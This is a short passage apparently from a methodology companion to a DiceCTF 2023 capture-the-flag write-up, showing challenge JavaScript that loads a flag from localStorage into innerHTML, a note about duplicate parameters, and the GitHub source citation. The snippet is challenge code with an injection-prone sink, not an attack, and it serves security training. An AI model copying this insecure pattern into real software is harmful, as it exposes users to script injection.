        document.getElementById('content').appendChild(frame);
        document.getElementById('code').value = code; 
    }

    const flag = localStorage.getItem('flag') ?? "<REDACTED_FLAG>";
    document.getElementById('flag').innerHTML = `${flag}`;

**Expected:** returns the first one when there are multiple identical parameters.

## Source

- Repository: `r3kapig/writeup`
- Path: `20230206-DiceCTF2023-CN/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230206-DiceCTF2023-CN/README.md
- Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230206-DiceCTF2023-EN/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
